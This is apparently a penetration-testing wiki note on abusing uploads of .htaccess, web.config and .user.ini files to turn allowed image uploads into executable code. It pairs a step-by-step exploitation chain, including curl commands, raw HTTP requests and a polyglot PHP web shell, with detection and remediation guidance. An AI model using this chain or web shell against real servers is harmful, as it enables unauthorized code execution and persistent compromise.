# Server Config File Upload

Uploading a server configuration file such as `.htaccess` or `web.config` into the upload directory changes how the server interprets *other* files there, so an allow-list that only ever permits "harmless" extensions can still be turned into code execution.

---

## Overview

Every technique in [[Upload-Filter-Bypass]] and [[Polyglot-Files]] tries to get an *executable* file past the filter. This note inverts the problem. Instead of smuggling code past the allow-list, you upload a file the allow-list happily permits — a configuration file — and that file rewrites the rules so that the *next* upload, with a perfectly innocent extension, is executed as code.

The reason this works is that several web servers read configuration from files placed *inside the content tree*, at request time, with no restart. Apache reads `.htaccess` from the directory being served. IIS reads `web.config` from the directory being served. If the upload directory is served by such a server, and the upload filter judges files only by extension or content type, then `.htaccess` and `web.config` sail through — they are not `.php`, they contain no PHP, they may even pass a text/plain check — and once written, they take effect for every sibling file.

This reframes what a "safe" allow-list is. An allow-list of `jpg, png, gif, txt` looks airtight against direct code upload. It is not airtight against a `.htaccess` that says "treat `.gif` as PHP", because now a `.gif` *is* code. The allow-list defended the wrong property: it controlled which extensions could be uploaded, not which extensions could execute — and the config file moves the second decision into attacker reach.

The defence is correspondingly specific and is the reason this technique is worth its own note: it is not enough to allow-list extensions and strip filenames. You must also ensure the upload directory cannot host a configuration file that the server will honour — which means denying those exact filenames, disabling override at the server level, and not serving uploads from a directory the server treats as configurable at all.

> [!warning] Authorized testing only
> A configuration-file upload changes server behaviour for *every* file in the target directory, including other users' content, and persists until removed. It is an intrusive change to a production system's request handling. Perform it only against systems you own or are explicitly authorized in writing to test, get the change signed off before you make it, and remove the uploaded config file the moment the test is complete.

---

## How It Works

### Apache: `.htaccess` as a per-directory configuration injection

Apache's `.htaccess` mechanism exists so that per-directory configuration can live in the directory rather than the main config. That is precisely a channel for putting configuration into a directory — and if that directory is writable by upload, the attacker supplies the configuration.

The directives that matter for turning a benign extension into code:

```apache
# VULNERABLE server state — an uploaded .htaccess the attacker wrote.
# Map an allowed image extension to the PHP handler.
AddType application/x-httpd-php .gif

# Alternatively, force the PHP handler on a chosen extension outright.
AddHandler application/x-httpd-php .gif

# Or turn any file the attacker later uploads under a known name into PHP,
# regardless of extension, via SetHandler in a scoped block.
<Files "avatar">
    SetHandler application/x-httpd-php
</Files>
```

After any of these is in place, a subsequent upload of `payload.gif` containing PHP is executed when requested — the extension the allow-list permitted is now a script extension for that directory. The image content of a [[Polyglot-Files|polyglot]] keeps it past any residual content check while the `.htaccess` supplies execution.

Two preconditions decide whether this works, and both are readable on a server you control:

- **`.htaccess` must be enabled for that directory.** The main config must grant `AllowOverride` covering at least `FileInfo` (for `AddType`/`AddHandler`/`SetHandler`). If `AllowOverride None` is set — the modern default for directories outside the document root — `.htaccess` files are ignored entirely and this technique is dead. Test it; do not assume it.
- **The server must be Apache.** Nginx and IIS have no `.htaccess` equivalent. On Nginx there is *no* per-directory drop-in config mechanism at all, which is a genuine architectural difference, not merely a different filename — a config upload cannot change Nginx behaviour.

A second, subtler Apache angle: even without changing a handler, an uploaded `.htaccess` can weaponise directives like `php_value auto_prepend_file` to make the server include an attacker-chosen file before every script in the directory, or set `Options +Indexes`, or rewrite requests. The handler mapping is the direct RCE, but any directive `AllowOverride` permits is now under attacker control.

### IIS: `web.config` as directory configuration

IIS reads `web.config` from the directory it serves, and it is XML that can register handlers and — critically — can itself contain executable content in some configurations. Two distinct routes:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!-- VULNERABLE server state — an uploaded web.config the attacker wrote. -->
<configuration>
  <system.webServer>
    <handlers accessPolicy="Read, Script, Write" />
    <!-- Map a benign extension to a scripting handler, or register a
         handler that executes uploaded files. -->
  </system.webServer>
</configuration>
```

The more notorious IIS route uses Classic ASP processing of `web.config` itself: on servers where Classic ASP is installed, a `web.config` containing an ASP `<% %>` block inside a construct that IIS evaluates can execute directly, making the config file *both* the configuration and the payload. This is version- and feature-dependent — it requires Classic ASP to be present and the relevant handler active — so it is a "test it against this specific target" technique rather than a universal one. State the IIS version and installed features when reporting it.

### Other stacks

- **Nginx**: no per-directory config file. A config upload has no effect. This is worth stating positively because candidates waste time trying `.htaccess` against Nginx; the correct pivot on Nginx is the parser, an inclusion sink, or a misconfigured `location` block — none of which a file upload can create.
- **`.user.ini`** (PHP-FPM/CGI): PHP reads a per-directory `.user.ini` and honours a subset of directives — notably `auto_prepend_file`. An uploaded `.user.ini` setting `auto_prepend_file` to an uploaded image can achieve prepend-based inclusion even on Nginx+PHP-FPM, subject to `user_ini.filename` being enabled (it is by default) and the directive being in the `PHP_INI_PERDIR` set. This is the closest Nginx-stack analogue to `.htaccess` and is frequently overlooked. There is a propagation delay governed by `user_ini.cache_ttl` (default 300 s).
- **Tomcat / Java**: a `web.xml` deployment descriptor is read at deploy time, not per request, so a runtime upload into a running app does not re-trigger it — this is not the same primitive.

---

## Finding It

This technique is the designated next step when [[Upload-Filter-Bypass]] has shown the extension allow-list is correctly enforced and the filename is not attacker-controlled. The allow-list being solid is what makes the config route relevant, not a sign to stop.

1. **Identify the server.** `Server:` header, error-page fingerprints, and behavioural tells (`.htaccess` vs `web.config` vs neither). This selects which config file to try and rules out Nginx for the drop-in route.
2. **Attempt to upload the config file under its exact required name.** The name is not negotiable — Apache honours only `.htaccess` (well, the configured `AccessFileName`, `.htaccess` by default), IIS only `web.config`, PHP only `.user.ini`. Note that `.htaccess` has an empty basename, which some upload validators reject outright and others treat as extensionless and allow.
3. **Confirm the config took effect.** Upload a benign file under the newly-mapped extension containing a harmless marker (`<?php echo 7*7; ?>`), request it, and check whether it executed (`49`) or was returned verbatim (`<?php echo 7*7; ?>`). Execution confirms both that the config was written *and* that override is enabled.
4. **If `.htaccess` is accepted but nothing changes**, `AllowOverride` is likely `None`, or the stack is not Apache. On a PHP-FPM stack, try `.user.ini` with `auto_prepend_file` and allow for the cache TTL before concluding it failed.
5. **Escalate to a handler mapping** only after the marker confirms execution, and prefer a polyglot payload so any content check on the *second* upload is also satisfied.

A concrete two-step confirmation:

```bash
# Step 1: upload the config that maps .gif to PHP
curl -F 'file=@htaccess.txt;filename=.htaccess;type=text/plain' \
     https://target.example/upload

# Step 2: upload a benign marker under the now-mapped extension
printf 'GIF89a;<?php echo 7*7; ?>' > marker.gif
curl -F 'file=@marker.gif;filename=marker.gif;type=image/gif' \
     https://target.example/upload

# Step 3: did it execute?
curl -s https://target.example/uploads/marker.gif
# "49"  -> config took effect, RCE confirmed
# "GIF89a;<?php echo 7*7; ?>"  -> config ignored (AllowOverride None or not Apache)
```

---

## Exploitation

Full chain against an Apache upload endpoint with a correct `jpg|png|gif|txt` allow-list and `AllowOverride FileInfo` on the upload directory:

**1. Upload the handler-mapping `.htaccess`:**

```apache
AddType application/x-httpd-php .gif
```

```http
POST /upload.php HTTP/1.1
Host: target.example
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="file"; filename=".htaccess"
Content-Type: text/plain

AddType application/x-httpd-php .gif
------b--
```

The filename has no extension the allow-list recognises; a validator keyed on extension either rejects the empty basename or lets it through as extensionless, and a content check sees plain text.

**2. Upload the payload under the now-executable extension**, as a polyglot so any content check passes:

```http
Content-Disposition: form-data; name="file"; filename="shell.gif"
Content-Type: image/gif

GIF89a;
<?php system($_GET['c']); ?>
```

**3. Execute:**

```http
GET /uploads/shell.gif?c=id HTTP/1.1
Host: target.example
```

```text
GIF89a;uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The allow-list was never bypassed. Both uploaded files have permitted characteristics — one is a text file with no script extension, the other is a valid GIF. The `.htaccess` moved the execution decision, and the polyglot satisfied the residual content check.

For the PHP-FPM/Nginx analogue, step 1 uploads a `.user.ini`:

```ini
auto_prepend_file = "/var/www/uploads/shell.gif"
```

and step 2 uploads the same polyglot GIF; PHP then includes it before every script in the directory once the `cache_ttl` window elapses.

---

## Impact

| Aspect | Detail |
| --- | --- |
| Remote code execution | The direct outcome — a benign extension becomes a script extension for the whole directory |
| Allow-list defeat without a filter bypass | Every uploaded file had permitted characteristics; the control was structurally insufficient, not evaded |
| Directory-wide effect | The config changes interpretation of *all* files there, including other users' uploads — a multi-tenant hazard |
| Persistence | The config file survives the session and keeps the directory hostile until it is found and removed |
| Non-handler abuse | `auto_prepend_file`, `Options`, rewrites, and other permitted directives extend control beyond the handler mapping |
| Information disclosure | `Options +Indexes` or directory-listing directives expose other users' uploaded files |

---

## Detection

- **Alert on the config filenames outright.** `.htaccess`, `web.config`, `.user.ini`, `httpd.conf`, `web.xml` appearing in an upload directory is never legitimate for a user-content path. This is the highest-signal, lowest-noise detection available and belongs at the point of storage.
- **Reject-then-observe.** If the upload validator rejects these names, log the attempt — a client trying to upload `.htaccess` to an avatar endpoint is unambiguous intent.
- **Handler-mapping changes.** File-integrity monitoring on the served directory should treat the appearance of any `.htaccess`/`web.config` as a change event, because it *is* a configuration change even though no server process was touched.
- **The marker-execution pattern in logs.** A small text/plain upload, immediately followed by an image upload and then a GET that returns computed output rather than image bytes, is the confirmation sequence and is visible in access logs.
- **Post-config extension anomalies.** After such a file exists, image extensions start being processed by the script handler — a jump in PHP/ASP processing for `.gif`/`.png` requests is a downstream symptom.
- **Content type served versus stored.** If a stored image begins being served with a script `Content-Type` or executing, the mapping has changed underneath it.

---

## Remediation

1. **Deny the configuration filenames explicitly at upload time.** Reject `.htaccess`, `web.config`, `.user.ini`, and any file with an empty basename or a leading dot, in addition to the extension allow-list. The allow-list alone does not cover these because their danger is not in an extension.
2. **Generate the stored filename server-side.** As everywhere in this module, if the attacker cannot control the stored name, they cannot write a file *named* `.htaccess` — a server-assigned random name plus your chosen extension makes the config-upload route structurally impossible. This is the single control that closes it completely.
3. **Set `AllowOverride None` on the upload directory (Apache).** With override disabled, an uploaded `.htaccess` is inert even if it lands. This should be the default for any directory holding untrusted content.
4. **Disable execution for the upload directory at the server level**, in the main configuration where an upload cannot reach it — `SetHandler none`/`RemoveHandler`, `php_admin_flag engine off`, or an equivalent that a per-directory `.htaccess` cannot re-enable. `php_admin_*` directives specifically cannot be overridden by `.htaccess`, unlike `php_flag`/`php_value`.
5. **Store uploads outside the web root** and serve through a gated script. A directory the server never treats as part of the content tree has no `.htaccess`/`web.config` semantics to abuse.
6. **On PHP-FPM, constrain `.user.ini`.** Set `user_ini.filename=` empty to disable per-directory INI processing for untrusted trees, or ensure uploads never land where PHP will read it.
7. **Serve user content from a separate origin** with its own minimal, statically-defined configuration and no scripting handlers registered at all.

A directory configured so that no uploaded config file can matter:

```apache
# Main server config (NOT an .htaccess) for the upload tree.
<Directory /var/app/storage/uploads>
    AllowOverride None
    php_admin_flag engine off
    <FilesMatch ".+\.ph(?:ar|p|tml|ps)$">
        Require all denied
    </FilesMatch>
    Options -ExecCGI -Indexes
    RemoveHandler .php .phtml .phar
</Directory>
```

`AllowOverride None` neutralises any uploaded `.htaccess`; `php_admin_flag engine off` cannot be re-enabled from `.htaccess`; and the directory ideally is not even under the document root, so none of this is reachable to begin with.

---

## References

- [Apache HTTP Server — .htaccess files (Configuration Files How-To)](https://httpd.apache.org/docs/2.4/howto/htaccess.html)
- [Apache HTTP Server — AllowOverride directive](https://httpd.apache.org/docs/2.4/mod/core.html#allowoverride)
- [Apache HTTP Server — mod_mime AddType / AddHandler](https://httpd.apache.org/docs/2.4/mod/mod_mime.html)
- [Microsoft — web.config and ASP.NET configuration files](https://learn.microsoft.com/en-us/aspnet/core/fundamentals/configuration/)
- [PHP Manual — .user.ini files](https://www.php.net/manual/en/configuration.file.per-user.php)
- [OWASP Cheat Sheet Series — File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)

---

## Related

- [[Upload-Filter-Bypass]] — the note this one continues; the config route is the answer when its allow-list holds.
- [[Polyglot-Files]] — supplies the image-valid payload for the second upload so a residual content check also passes.
- [[Archive-Extraction-Attacks]] — another way a permitted upload writes an attacker-chosen path, including a config file.
- [[Local-File-Inclusion-to-Remote-Code-Execution-Techniques]] — `auto_prepend_file` as an inclusion primitive overlaps with the LFI escalation catalogue.
- [[Misconfiguration-Vulnerabilities]] — `AllowOverride`, handler mappings, and the server settings that decide whether this works at all.
- [[File-Upload-Vulnerabilities]] — the module hub; this is the configuration-file-upload row of its attack-surface table.
